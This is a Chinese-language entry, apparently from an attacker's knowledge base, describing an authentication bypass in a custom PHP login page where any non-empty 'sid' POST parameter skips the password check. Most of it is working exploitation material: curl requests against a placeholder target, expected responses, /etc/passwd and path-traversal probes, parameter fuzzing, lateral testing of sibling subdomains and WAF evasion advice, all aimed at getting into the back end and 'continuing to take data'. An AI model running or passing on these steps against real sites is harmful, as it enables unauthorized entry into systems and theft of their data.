# 登录首页 index.php 的 sid 参数旁路：跳过账号口令校验 → include_once(main.php) 已登录分支

## 前置条件
- 目标为自研 PHP 登录首页：`GET /` 直接就是登录表单（无框架路由），POST 到同一路径处理。
- 代码中存在形如 `if (!empty($_POST['sid'])) { include_once('<docroot>/main.php'); }` 的隐藏分支，
  该分支内**没有** user/pass 的 md5 / preg_match 校验。
- `display_errors=On`：include 失败会以 Warning 形式写进 HTTP 响应体。Off 时绕过逻辑仍成立，
  但没有回显，需要用响应字节差异判断。
- 必须访问真实 vhost（真实子域，或 `--resolve` 指定 IP）；只发源站 IP + Host 可能落到默认 vhost 不触发。

## 复现

```bash
# 0) 基线：证明口令校验在跑
curl -sS -i --noproxy '*' -X POST 'http://TARGET/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user=admin&pass=admin'

# 期望：HTTP/1.1 200 OK，59 字节
#   <script>alert("账号或密码错误!");history.back();</script>

# 1) 非空 sid + 错误口令：校验被整体跳过
curl -sS -i --noproxy '*' -X POST 'http://TARGET/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'sid=1&user=admin&pass=wrongpass'

# 期望：HTTP/1.1 200 OK，约 351 字节，无 alert，出现：
#   Warning: include_once(<docroot>/main.php): failed to open stream:
#     No such file or directory in <docroot>/index.php on line 13
#   Warning: include_once(): Failed opening '<docroot>/main.php' for inclusion
#     (include_path='.:/www/server/php/53/lib/php') in <docroot>/index.php on line 13

# 2) 数组型 sid：验证判据是 isset/非空，而非数值解析
curl -sS --noproxy '*' -X POST 'http://TARGET/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'sid[]=1'

# 3) include 目标是否存在
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  --noproxy '*' 'http://TARGET/main.php'
# 404 → 当前部署缺 main.php；200 → 免鉴权直接进后台，继续拿数据

# 4) 站群横向：d1 / g1 / w1 等每个子域各发一次
```

## 判据
1. **基线**：POST 错误口令 → 200 且正文含 `alert("账号或密码错误!")`，Body 极小（约 59 字节）。
2. **旁路**：同一请求体加 `sid=<任意非空>`（含 `sid[]=1`）后 ——
   - 失败提示（alert）消失；
   - 响应体变大，并出现 `include_once(...)/main.php` 的 Warning（display_errors=On），
     或直接返回后台页面（main.php 存在时）；
   - 失败提示消失 + 进入 include 路径 = 账号口令校验被跳过，流程已走到“已登录主程序”分支。
3. **横向**：多个子域返回同一份响应体/同一 Warning 行号 → 同一 docroot、同一套代码多角色入口。

## 分支常量性（确认不是 LFI）
以下取值全部仍指向 `<docroot>/main.php`，sid 值不参与 include 路径拼接：

```
sid=../cnclass/config
sid=/etc/passwd
sid=1&dir=../cnclass
sid=1&path=../cnclass
sid=1&site=../cnclass
sid=1&file=../cnclass
```

另对 129 个常见参数名（action/do/m/page/file/include/user/pass…）做标量与数组型逐一测试，
只有 `sid` 产生分支差异 → 是硬编码的条件判断，不是通用参数注入。

## 影响边界
- **main.php 存在**：等同免鉴权进入主程序（前台/代理/管理后台视部署而定），可直接做越权读取、
  修改等已登录操作 —— 实际为高危逻辑缺陷。
- **main.php 缺失**（本次实测情况）：仅两条 include Warning，泄露
  **绝对路径 / 源码文件名 / 源码行号（index.php:13）/ PHP 版本路径（php/53）/ docroot 命名**；
  无后台数据可达。价值在于：精确定位登录处理器第 13 行的分支逻辑，给后续
  同 IP 兄弟站枚举、备份文件猜解、上传落点推断提供坐标。

## 失败时的常见原因
- **带 sid 仍返回「账号或密码错误」**：该部署没有这个分支；或参数从 GET/Cookie 取，换位置重试。
- **既无 Warning 也无后台内容**：display_errors=Off 且 main.php 不存在，页面空白/500；
  与基线做字节对比仍可判断进入了不同分支。
- **同时出现 md5()/preg_match() 类型 Warning**：那是数组参数类型告警通道（知识库条目 535），
  机制与本条不同 —— 535 是信息泄露，本条是鉴权旁路。
- **多个子域响应不一致**：不是同一 docroot，独立部署需分别评估。
- **403 / 连接重置**：前置 WAF 拦 `sid`，试换编码或把 sid 放 GET 查询串。

## 关联
- 同目标 535（`php-login-array-param-warning-absolute-path-vhost-disclosure`）：
  同站群、同为登录 index.php，但那一条是 `pass[]=x` 触发 md5()/preg_match() Warning 的
  **路径泄露**，明确不构成认证绕过；本条是 `sid` 触发**鉴权旁路**。两条不重复，可同时用：
  535 定位源码/目录，本条证明登录校验可被参数跳过。
- 参数名扫描可套用知识库 325「参数钥匙串」：一次请求携带大量候选参数 `=1`，
  对比响应字节找分叉，再逐个隔离。
